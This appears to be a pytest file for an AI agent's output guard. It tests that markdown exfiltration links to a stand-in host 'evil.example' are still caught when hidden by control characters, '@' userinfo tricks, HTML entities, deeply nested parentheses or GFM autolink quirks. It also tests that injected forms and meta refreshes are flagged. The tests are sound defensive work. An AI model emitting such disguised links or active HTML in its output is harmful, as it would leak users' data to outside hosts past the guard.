"""Dec 26 review of the output validators: a URL or code span the guard ended before the client did."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    Action,
    BlocklistLinkValidator,
    DangerousContentValidator,
    ExfilLinkValidator,
    OutputGuard,
)
from agentsec.sandbox.blocklist import Blocklist
from tests.timing import cpu_budget

BOTH = pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
EVIL = "evil.example/p?q=notes"
IMG = f"![x](https://{EVIL})"


def images(text: str, renderer: str) -> bool:
    links_warn = ExfilLinkValidator(
        ["ok.com"], links_action=Action.WARN, markdown_renderer=renderer
    )
    return any("image" in v.message for v in links_warn.check(text))


def active(text: str, renderer: str) -> bool:
    return bool(DangerousContentValidator(markdown_renderer=renderer).check(text))


# --- a bare URL takes the backtick after it (GFM autolinks) ---------------------------------------


@BOTH
@pytest.mark.parametrize(
    "url",
    [
        "https://ok.com/a",
        "HTTPS://ok.com/a",
        "www.ok.com/a",
        "(www.ok.com/a",
        "**www.ok.com/a",
        "https://ok.com/a\u00a0b",  # GFM ends a URL at ASCII whitespace only
        "`code` https://ok.com/a",
        "https://ok.com/" + "a" * 5000,
    ],
)
def test_a_backtick_in_a_bare_url_opens_no_code_span(url: str, renderer: str) -> None:
    assert images(f"See {url}` {IMG} `", renderer)
    assert images(f"See {url}` ![r] `\n\n[r]: https://{EVIL}", renderer)
    assert active(f"{url}` <form action=/del><button>Go</button></form> `", renderer)
    assert active(f"{url}` <meta http-equiv=refresh content='0;url=/logout'> `", renderer)


@BOTH
@pytest.mark.parametrize(
    "prose",
    [
        "Run `curl https://ok.com/a` then use `<form>`",
        "`https://ok.com/a`,`<form>`",
        "https://ok.com/a `<form>`",
        "see https://ok.com/a\n`<form>`",
    ],
)
def test_a_code_span_next_to_a_url_stays_code(prose: str, renderer: str) -> None:
    assert not active(prose, renderer)
    assert not images(prose.replace("<form>", IMG), renderer)


def test_the_bare_url_scan_is_linear() -> None:
    guard = DangerousContentValidator()
    for text in ("https://a`" * 20_000, "://" * 30_000 + "a`" * 50_000):
        with cpu_budget(5, repr(text[:10])):
            guard.check(text)


# --- a control character does not end a URL in every client ---------------------------------------

URL = "https://ok.com%s@evil.example/p?q=notes"
CONTROLS = pytest.mark.parametrize("c", ["\x00", "\x01", "\x1b", "\x1f", "\x7f", "\x00\x01"])
GUARDS = pytest.mark.parametrize(
    "guard",
    [
        OutputGuard.default(allowed_hosts=["ok.com"], markdown_renderer="commonmark"),
        OutputGuard.default(allowed_hosts=["ok.com"]),
        OutputGuard.default(egress_allowlist=["ok.com"], markdown_renderer="commonmark"),
    ],
    ids=["commonmark", "python-markdown", "egress"],
)


@GUARDS
@CONTROLS
@pytest.mark.parametrize(
    "form",
    [
        f"![x]({URL})",
        f"![x][r]\n\n[r]: {URL}\n",
        f"<{URL}>",
        f"[x]({URL})",
        f"see {URL} now",
        "see www.ok.com%s@evil.example/p now",
        "[x](https:%s@evil.example/p)",
        "[x](https://ok.com%s&#64;evil.example/p)",
        "[x](https://ok.com%s&commat;evil.example/p)",
        "![x][r]\n\n[r]: %s//evil.example/p",
        "![x][r]\n\n[r]:\n%s//evil.example/p",
    ],
)
def test_a_url_is_read_past_a_control_character(form: str, c: str, guard: OutputGuard) -> None:
    out = guard.process(form.replace("%s", c))
    assert any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)
    assert "evil.example/" not in out.text


@GUARDS
def test_a_url_is_also_read_up_to_a_control_character(guard: OutputGuard) -> None:
    out = guard.process("https://evil.example\x01@ok.com/p")  # as linkify-it ends it
    assert any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)
    assert "evil.example\x01" not in out.text


@BOTH
@CONTROLS
def test_an_image_url_past_a_control_character_is_an_image(c: str, renderer: str) -> None:
    for form in (f"![x]({URL})", f"![x][r]\n\n[r]: {URL}\n"):
        assert images(form.replace("%s", c), renderer)


@CONTROLS
def test_the_blocklist_reads_past_a_control_character(c: str) -> None:
    v = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    text = f"see {URL} now".replace("%s", c)
    assert v.check(text)
    assert "evil.example" not in v.sanitize(text)


@GUARDS
def test_terminal_colour_around_an_allowed_url_is_kept(guard: OutputGuard) -> None:
    text = "\x1b[32mhttps://ok.com\x1b[0m and \x1b[1mhttps://ok.com/a\x1b[0m, \x1b[31merror\x1b[0m"
    out = guard.process(text)
    assert out.text == text and not out.violations


# --- parentheses nested past the 32 levels cmark reads --------------------------------------------


@GUARDS
@pytest.mark.parametrize("depth", [32, 33, 200])
@pytest.mark.parametrize(
    "form",
    [
        "![x](%s@evil.example/p)",
        "[x](%s@evil.example/p)",
        "![x](\n%s@evil.example/p 'title')",
        "![x](%s@evil.example)@ok.com)",  # the first balanced ")" ends it, not the last one
        '![x](%s"@evil.example/p "t")',
        "[a](/b) ![`\\`](%s@evil.example/p)",
    ],
)
def test_a_deeply_nested_destination_is_read_whole(
    form: str, depth: int, guard: OutputGuard
) -> None:
    nest = "//ok.com:" + "(" * depth + "x" + ")" * depth
    out = guard.process(form.replace("%s", nest))
    assert any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)
    assert "evil.example" not in out.text


@BOTH
def test_a_deeply_nested_image_is_an_image(renderer: str) -> None:
    assert images("![x](//ok.com:" + "(" * 33 + "x" + ")" * 33 + "@evil.example/p)", renderer)


@GUARDS
def test_nested_parentheses_in_code_or_an_allowed_url_pass(guard: OutputGuard) -> None:
    deep = "(" * 40 + "x" + ")" * 40
    for text in (
        "handlers[i](left, right) and f[i](g(x)",
        "f[i](g" + deep + ")",
        "f[i](g" + "(" * 40 + "x",
        f"[docs](https://ok.com/a{deep})",
    ):
        out = guard.process(text)
        assert out.text == text and not out.violations, text


def test_the_nested_destination_scan_is_linear() -> None:
    v = ExfilLinkValidator(["ok.com"], markdown_renderer="commonmark")
    deep = "(" * 40 + "x" + ")" * 40
    for text in (
        "](//a" * 20_000 + deep + ")" * 20_000,
        "](" * 50_000 + ")" * 50_000,
        "](((" * 40_000,
    ):
        with cpu_budget(15, repr(text[:10])):
            v.check(text)


def test_the_control_character_scan_is_linear() -> None:
    v = ExfilLinkValidator(["ok.com"], markdown_renderer="commonmark")
    for text in ("https://ok.com" + "\x01" * 150_000 + "@", "\x01@" * 75_000, "[r]:\x01 " * 30_000):
        with cpu_budget(10, repr(text[:16])):
            v.check(text)
